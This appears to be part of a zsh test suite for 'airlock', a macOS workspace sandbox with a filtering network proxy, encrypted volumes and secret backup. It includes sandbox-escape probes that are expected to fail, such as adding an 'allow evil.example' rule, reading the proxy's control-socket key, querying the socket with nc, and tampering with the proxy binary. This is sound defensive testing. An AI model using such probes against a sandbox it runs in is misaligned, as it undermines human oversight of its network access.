for i in en0 en1 en2 en3; do ip=$(ipconfig getifaddr $i 2>/dev/null) && [[ -n $ip ]] && break; done
web=$(mktemp -d); weblog=$(mktemp); print hello-from-web >$web/index.html
( cd $web && exec python3 -u -m http.server 18080 --bind 0.0.0.0 ) >/dev/null 2>$weblog &
web_pid=$!
for i in {1..30}; do curl -fsS -m 2 -o /dev/null http://127.0.0.1:18080/ 2>/dev/null && break; sleep 0.3; done
net() { zsh $A net ci-a "$@" >/dev/null 2>&1 }
state=$HOME/.config/airlock/state

if [[ ! -x $PB ]]; then
  bad "airlock-proxy is built (scripts/build-proxy)"
elif [[ -z $ip ]] || ! curl -fsS -m 3 http://$ip:18080/ 2>/dev/null | grep -q hello-from-web; then
  xfail "F6: network tests not run, no test server on an interface address of this Mac (ip='$ip')"
else
  expect "mode off: the network is open (baseline)"            yes "curl -fsS -m 5 http://$ip:18080/ | grep -q hello-from-web"
  net mode log && ok "airlock net mode log" || bad "airlock net mode log"
  prof=$(zsh $A profile ci-a 2>/dev/null)
  [[ $prof == *'(deny network-outbound (remote ip "*:*"))'* ]] && ok "the profile denies outbound connections" || bad "the profile denies outbound connections"
  expect "no direct connection to another address"             no  "curl -fsS -m 5 --noproxy '*' http://$ip:18080/"
  expect "no direct connection to localhost"                   no  "curl -fsS -m 5 --noproxy '*' http://127.0.0.1:18080/"
  expect "no name lookup inside (curl: could not resolve)"     yes "curl -s -m 5 --noproxy '*' -o /dev/null http://example.com/; [ \$? -eq 6 ]"
  expect "this Mac is not reachable through the proxy"         no  "curl -fsS -m 5 http://$ip:18080/"
  expect "localhost is not reachable through the proxy"        no  "curl -fsS -m 5 --noproxy '' -x \"\$http_proxy\" http://127.0.0.1:18080/"
  net port 18080
  expect "a listed local port is reachable directly"           yes "curl -fsS -m 5 http://127.0.0.1:18080/ | grep -q hello-from-web"
  expect "mode log: an unlisted host passes through the proxy" yes "curl -fsS -m 5 http://$ip:18080/ | grep -q hello-from-web"
  expect "a request without the session token gets 407"        yes "p=\${http_proxy##*@}; [ \"\$(curl -s -o /dev/null -w '%{http_code}' -m 5 --noproxy '' -x http://\$p http://$ip:18080/)\" = 407 ]"
  expect "a pipe through the proxy works (ssh ProxyCommand)"   yes "printf 'GET / HTTP/1.0\r\n\r\n' | $ra/.airlock/bin/airlock-proxy connect $ip 18080 | grep -q hello-from-web"
  grep -q 'ProxyCommand=.*airlock-proxy.* connect %h %p' $ra/.airlock/bin/ssh 2>/dev/null && ok "the ssh wrapper goes through the proxy" || bad "the ssh wrapper goes through the proxy"
  expect "git uses the ssh wrapper"                            yes "[ \"\$GIT_SSH_COMMAND\" = \"'$ra/.airlock/bin/ssh'\" ]"
  expect "the workspace cannot change its network list"        no  "echo 'allow evil.example' >> $ra/.airlock/network"
  expect "the workspace cannot write the network log"          no  "echo x >> $ra/.airlock/net.log"
  expect "nor the older half the proxy keeps beside it"        no  "echo x >> $ra/.airlock/net.log.1"
  expect "the workspace cannot replace its copy of the proxy"  no  "echo x > $ra/.airlock/bin/airlock-proxy"
  # the control socket: whoever reaches it answers the questions of mode ask
  inside "sleep 6" >/dev/null 2>&1 &
  job=$!
  ctl_sock=
  for i in {1..40}; do ctl_sock=($state/ci-a.proxy.*.sock(N)); ctl_sock=${ctl_sock[1]:-}; [[ -n $ctl_sock ]] && break; sleep 0.1; done
  if [[ -n $ctl_sock ]] && $PB ctl $ctl_sock status 2>/dev/null | grep -q '^mode=log'; then
    expect "the control socket of the proxy is out of reach"   no  "printf 'x status\n' | nc -U $ctl_sock | grep -q ."
    expect "the key of the control socket is unreadable"       no  "cat $ctl_sock.key"
  else
    bad "the control socket of a running session answers outside ('$ctl_sock')"
  fi
  wait $job
  out=$(zsh $A net ci-a log 2>/dev/null)
  [[ $out == *" log "*"$ip:18080"* ]] && ok "airlock net log shows what passed unlisted" || bad "airlock net log shows what passed unlisted"
  print -r -- "2026-01-01T00:00:00Z"$'\t'"log"$'\t'"older.example:443"$'\t'"test" >$ra/.airlock/net.log.1
  out=$(zsh $A net ci-a log 2>&1)
  [[ $out == *"older.example:443"*"$ip:18080"* ]] && ok "airlock net log also reads the rotated file, older lines first" || bad "airlock net log also reads the rotated file, older lines first: ${${out//$'\n'/ }[1,300]}"
  rm -f $ra/.airlock/net.log.1

  # the session token never appears in an argument list
  samples=$(mktemp)
  ( while :; do ps -axo args= 2>/dev/null; done >$samples ) &
  sampler=$!
  tok=$(inside 'echo "$AIRLOCK_PROXY"; sleep 2' 2>/dev/null)
  kill $sampler 2>/dev/null; wait $sampler 2>/dev/null
  tok=${${tok#*airlock:}%%@*}
  if [[ ! $tok =~ '^[0-9a-f]{32}$' ]]; then bad "the session token stays out of the process list (no token seen inside: '${tok[1,40]}')"
  elif print -r -- $tok >$samples.tok; grep -qF -f $samples.tok $samples; then   # the token from a file: as an argument, this grep itself would be in the list
    bad "the session token stays out of the process list ($(grep -F -f $samples.tok $samples | sort -u | head -3 | cut -c1-200 | tr -d '0-9a-f' | tr '\n' '|'))"
  else ok "the session token stays out of the process list"; fi
  rm -f $samples $samples.tok

  # `open <url>` asks a program outside the sandbox to fetch it: the browser is
  # not behind the proxy. Only judged if a browser on this machine fetches at all.
  open -g "http://$ip:18080/open-outside" 2>/dev/null
  for i in {1..40}; do grep -q open-outside $weblog && break; sleep 0.25; done
  if grep -q open-outside $weblog; then
    inside "open -g 'http://$ip:18080/open-inside'" >/dev/null 2>&1
    sleep 6
    grep -q open-inside $weblog && bad "open <url> does not reach a browser outside" || ok "open <url> does not reach a browser outside"
  else
    xfail "open <url> from inside: not checked, no browser fetched the test page on this machine"
  fi

  # learn: what mode log recorded becomes the list
  print a | zsh $A net ci-a learn >/dev/null 2>&1
  out=$(zsh $A net ci-a 2>/dev/null)
  [[ $out == *$'\n'"allow    $ip:18080"$'\n'* ]] && ok "airlock net learn turns recorded hosts into the list" || bad "airlock net learn turns recorded hosts into the list (${${out//$'\n'/ }[1,160]})"
  net remove $ip:18080

  net mode enforce
  out=$(inside "curl -sS -m 5 http://$ip:18080/" 2>&1)
  [[ $out == *"airlock net ci-a allow $ip:18080"* && $out != *hello-from-web* ]] && ok "mode enforce: an unlisted host is refused, with the command that allows it" || bad "mode enforce: an unlisted host is refused, with the command that allows it (${${out//$'\n'/ }[1,160]})"
  net allow $ip:18080
  expect "mode enforce: a listed host works"                   yes "curl -fsS -m 5 http://$ip:18080/ | grep -q hello-from-web"
  net deny $ip:18080
  expect "a deny line wins"                                    no  "curl -fsS -m 5 http://$ip:18080/"
  net remove $ip:18080
  out=$(zsh $A run ci-a -- /bin/zsh -ic 'al net' </dev/null 2>&1)
  [[ $out == *"mode     enforce"* && $out == *"$ip:18080"* ]] && ok "al net shows the mode and what was refused" || bad "al net shows the mode and what was refused (${${out//$'\n'/ }[1,200]})"
  out=$(zsh $A run ci-a -- /bin/zsh -ic 'al net allow example.com' </dev/null 2>&1)
  [[ $out == *"outside the sandbox"* ]] && ok "al net cannot change the list" || bad "al net cannot change the list"

  # mode ask: the connection waits until someone outside decides
  net mode ask
  answered=
  answer() {   # once|always|deny: answers the next question of ci-a from outside
    local s line i
    for i in {1..150}; do
      for s in $state/ci-a.proxy.*.sock(N); do
        line=$($PB ctl $s pending 2>/dev/null)
        [[ $line == <->$'\t'* ]] && { answered=$($PB ctl $s decide ${line%%$'\t'*} $1 2>&1); return }
      done
      sleep 0.1
    done
    return 1
  }
  asked=$(mktemp)
  inside "curl -fsS -m 30 http://$ip:18080/" >$asked 2>&1 &
  job=$!
  answer once; wait $job
  grep -q hello-from-web $asked && ok "mode ask: allowed from outside, the waiting connection goes on" || bad "mode ask: allowed from outside, the waiting connection goes on ($(head -c 160 $asked | tr '\n' ' '))"
  inside "curl -fsS -m 30 http://$ip:18080/" >$asked 2>&1 &
  job=$!
  answer deny; wait $job
  grep -q hello-from-web $asked && bad "mode ask: denied from outside" || ok "mode ask: denied from outside"
  expect "mode ask: no answer counts as denied"                no  "curl -fsS -m 30 http://$ip:18080/"
  inside "curl -fsS -m 30 http://$ip:18080/" >$asked 2>&1 &
  job=$!
  answer always; wait $job
  out=$(zsh $A net ci-a 2>/dev/null)
  if grep -q hello-from-web $asked && [[ $out == *$'\n'"allow    $ip:18080"$'\n'* ]]; then ok "mode ask: 'always' is stored in the client's list"
  else bad "mode ask: 'always' is stored in the client's list ($(head -c 100 $asked | tr '\n' ' ') / proxy said: ${${answered//$'\n'/ }[1,200]} / ${${out//$'\n'/ }[1,120]})"; fi
  rm -f $asked
  T 60 zsh $A run ci-a -- /usr/bin/true </dev/null >/dev/null 2>&1 && ok "a change made by airlock itself needs no confirmation at the next start" || bad "a change made by airlock itself needs no confirmation at the next start"

  # a list changed behind airlock's back is shown and needs a terminal to confirm
  print -r -- "allow evil.example" >>$ra/.airlock/network
  out=$(T 60 zsh $A run ci-a -- /usr/bin/true </dev/null 2>&1) && bad "a network list changed by hand is not used without confirmation" || {
    [[ $out == *evil.example* ]] && ok "a network list changed by hand is not used without confirmation" || bad "a network list changed by hand is not used without confirmation (${${out//$'\n'/ }[1,160]})" }
  net remove evil.example

  sleep 3
  pgrep -f "airlock-proxy.* --client ci-a " >/dev/null && bad "the proxy ends with its session" || ok "the proxy ends with its session"
  left=($state/ci-a.proxy.*(N))
  (( ${#left} )) && bad "the proxy removes its control socket and key (${left:t})" || ok "the proxy removes its control socket and key"
  net mode off
  prof=$(zsh $A profile ci-a 2>/dev/null)
  [[ -n $prof && $prof != *'remote ip'* ]] && ok "mode off removes the network rules from the profile" || bad "mode off removes the network rules from the profile"
fi
kill $web_pid 2>/dev/null; rm -rf $web $weblog

print "== backup into a password manager that is not in AIRLOCK_SECRETS"
# a stand-in for the 1Password CLI: accepts an item on stdin, knows no items
fop=$(mktemp -d)
print -r -- '#!/bin/sh
case "$1 $2" in "item create") cat >/dev/null ;; "item get") exit 1 ;; esac
exit 0' >$fop/op; chmod +x $fop/op
out=$(zsh $A doctor 2>&1)
[[ $out == *"only in this Mac's keychain for:"*ci-a* ]] && ok "doctor names a client whose password is only in the keychain" || bad "doctor names a client whose password is only in the keychain"
PATH=$fop:$PATH zsh $A secret ci-a backup op >/dev/null 2>&1 </dev/null
out=$(zsh $A doctor 2>&1)
if [[ $out == *"only in this Mac's keychain for:"* && ${out#*only in this Mac\'s keychain for:} != *ci-b* ]]; then bad "doctor still names the other clients"
elif [[ ${${(M)${(f)out}:#*only in this Mac*}[1]} == *ci-a* ]]; then bad "doctor counts a backup made with 'secret <client> backup op'"
else ok "doctor counts a backup made with 'secret <client> backup op'"; fi
rm -rf $fop
# no client has a secrets.env here: doctor must not wait for input
T 30 env AIRLOCK_MOUNTS=$(mktemp -d) zsh $A doctor >/dev/null 2>&1; rc=$?
(( rc != 142 )) && ok "doctor finishes when no client has a secrets.env" || bad "doctor finishes when no client has a secrets.env (it waited for input)"

print "== recovery file"
rec=$(mktemp -u).enc
if print -r -- $'correct horse battery\ncorrect horse battery' | zsh $A secret export $rec >/dev/null 2>&1 && [[ -s $rec ]]; then
  ok "secret export"
  security delete-generic-password -s airlock -a ci-b &>/dev/null
  zsh $A close ci-b >/dev/null 2>&1
  if print -r -- 'correct horse battery' | zsh $A secret import $rec >/dev/null 2>&1 && zsh $A run ci-b -- /usr/bin/true </dev/null >/dev/null 2>&1; then
    ok "secret import restores a lost keychain entry and the volume opens"
  else bad "secret import restores a lost keychain entry and the volume opens"; fi
  print -r -- 'wrong passphrase!!' | zsh $A secret import $rec >/dev/null 2>&1 && bad "import rejects a wrong passphrase" || ok "import rejects a wrong passphrase"
else bad "secret export"; fi
rm -f $rec

print "== airlock info inside"
out=$(inside "airlock info" 2>&1)
[[ $out == *'workspace for the client "ci-a"'*"Clipboard: closed"* ]] && ok "airlock info runs inside without an interactive shell and tells the state" || bad "airlock info runs inside: ${${out//$'\n'/ | }[1,300]}"
expect "the workspace cannot change the claude starter or its briefing" no "echo x >> $ra/.airlock/bin/claude || echo x >> $ra/.airlock/zsh/workspace.zsh"
mkdir -p $ra/fakebin; print -r -- '#!/bin/sh
printf "%s\n" "$1"' >$ra/fakebin/claude; chmod +x $ra/fakebin/claude
out=$(inside "PATH=\$PATH:$ra/fakebin claude" 2>&1)
[[ $out == "--append-system-prompt" ]] && ok "claude started inside gets the briefing" || bad "claude started inside gets the briefing: ${${out//$'\n'/ | }[1,300]}"
rm -rf $ra/fakebin

print "== reload"
# a stand-in for the shell: notes what it sees, asks for a reload the first time
print -r -- '#!/bin/sh
n=$(wc -l <"$AIRLOCK_ROOT/reload.log" 2>/dev/null || echo 0)
airlock info | grep -o "Clipboard: [a-z]*" >>"$AIRLOCK_ROOT/reload.log"
[ "$n" -eq 0 ] || exit 0
sleep 8
exit 87' >$ra/fakeshell; chmod +x $ra/fakeshell
rm -f $ra/reload.log
( while [[ ! -s $ra/reload.log ]]; do sleep 0.3; done; zsh $A share ci-a clipboard >/dev/null 2>&1 ) &
watcher=$!
out=$(AIRLOCK_SHELL=$ra/fakeshell T 120 zsh $A shell ci-a </dev/null 2>&1); rc=$?
wait $watcher 2>/dev/null
[[ $rc == 0 && $(<$ra/reload.log) == "Clipboard: closed"$'\n'"Clipboard: open" ]] && ok "airlock reload starts the shell again, with what was opened outside in the meantime" || bad "airlock reload starts the shell again with the new settings: rc=$rc log=${$(<$ra/reload.log 2>/dev/null)//$'\n'/ | } out=${${out//$'\n'/ | }[1,300]}"
zsh $A isolate ci-a clipboard >/dev/null 2>&1
T 60 zsh $A run ci-a -- /bin/sh -c 'exit 87' </dev/null >/dev/null 2>&1; rc=$?
[[ $rc == 87 ]] && ok "airlock run does not loop on that exit code" || bad "airlock run does not loop on that exit code: rc=$rc"
rm -f $ra/fakeshell $ra/reload.log

print "== close says who is in the way"
T 60 zsh $A run ci-a -- /usr/bin/true </dev/null >/dev/null 2>&1
print x >$ra/busy.txt
( cd $ra/repos && exec sleep 300 ) &
hold1=$!
sleep 300 <$ra/busy.txt &
hold2=$!
out=$(T 120 zsh $A close ci-a 2>&1); rc=$?
[[ $rc != 0 && $out == *"sleep, pid $hold1: is in the folder repos"* ]] && ok "close names the program that sits in a folder of the volume" || bad "close names the program that sits in a folder of the volume: rc=$rc ${${out//$'\n'/ | }[1,600]}"
[[ $out == *"sleep, pid $hold2: 1 open files, none for writing"*"for example busy.txt"* ]] && ok "and the one with an open file, with an example" || bad "and the one with an open file, with an example: ${${out//$'\n'/ | }[1,600]}"
[[ $out == *"nothing is open for writing, so forcing loses no data: airlock close -f ci-a"* ]] && ok "read-only use: it says that forcing loses nothing" || bad "read-only use: it says that forcing loses nothing"
sleep 300 >>$ra/busy.txt &
hold3=$!
out=$(T 120 zsh $A close ci-a 2>&1)
[[ $out == *"pid $hold3: 1 open files, 1 of them for writing"* && $out != *"forcing loses no data"* && $out == *"what they have not saved is lost"* ]] && ok "a file open for writing: it warns before forcing" || bad "a file open for writing: it warns before forcing: ${${out//$'\n'/ | }[1,600]}"
kill $hold1 $hold2 $hold3 2>/dev/null; wait $hold1 $hold2 $hold3 2>/dev/null
T 120 zsh $A close ci-a >/dev/null 2>&1 && ok "once they are gone it closes without force" || bad "once they are gone it closes without force"

out=$(zsh $A close -a 2>&1); left=$(zsh $A list | grep '●')
[[ -z $left ]] && ok "close --all unmounts everything (no force)" || bad "close --all unmounts everything (no force): ${${out//$'\n'/ }[1,900]} | still mounted: ${left//$'\n'/ }"

print "== compact"
# the other test volumes are 200 MB and full-size on disk from the start: this needs room to grow and shrink
rc3=$AIRLOCK_MOUNTS/ci-c
AIRLOCK_SIZE=2g zsh $A new ci-c >/dev/null 2>&1 || bad "airlock new ci-c"
out=$(inside "echo kept >$rc3/compact-marker && head -c 400000000 /dev/urandom >$rc3/.airlock/tmp/big && sync" ci-c 2>&1) || bad "compact: test setup, writing 400 MB: ${${out//$'\n'/ }[1,300]}"
zsh $A compact ci-c >/dev/null 2>&1 && bad "compact refuses an open client" || ok "compact refuses an open client"
zsh $A close ci-c >/dev/null 2>&1
full=$(du -sk $AIRLOCK_VAULTS/ci-c.sparsebundle | awk '{print $1}')
inside "rm $rc3/.airlock/tmp/big && sync" ci-c >/dev/null 2>&1
zsh $A close ci-c >/dev/null 2>&1
before=$(du -sk $AIRLOCK_VAULTS/ci-c.sparsebundle | awk '{print $1}')
out=$(T 300 zsh $A compact ci-c 2>&1); rc=$?
after=$(du -sk $AIRLOCK_VAULTS/ci-c.sparsebundle | awk '{print $1}')
(( rc == 0 && full > 390000 && full - after > 300000 )) && ok "compact gives the room of a deleted 400 MB file back ($(( full / 1024 )) MB with the file, $(( before / 1024 )) MB after deleting, $(( after / 1024 )) MB after compact)" || bad "compact gives the room of a deleted 400 MB file back: rc=$rc full=$full before=$before after=$after ${${out//$'\n'/ }[1,400]}"
[[ $(inside "cat $rc3/compact-marker" ci-c 2>/dev/null) == kept ]] && ok "the volume opens after compact and its files are there" || bad "the volume opens after compact and its files are there"
zsh $A close -a >/dev/null 2>&1
att=$(hdiutil info | grep -F "$AIRLOCK_VAULTS/" | sed 's/.*: //' | tr '\n' ' ')
[[ -z $att ]] && ok "close -a leaves no image attached" || bad "close -a leaves no image attached (still attached: $att)"
out=$(T 300 zsh $A compact -a 2>&1) && ok "compact -a runs over every closed client" || bad "compact -a runs over every closed client (${${out//$'\n'/ }[1,900]})"

print "\n$pass passed, $failed failed, $known known gaps"
print -r -- "::notice title=airlock tests::$pass passed, $failed failed, $known known gaps"
(( failed == 0 ))
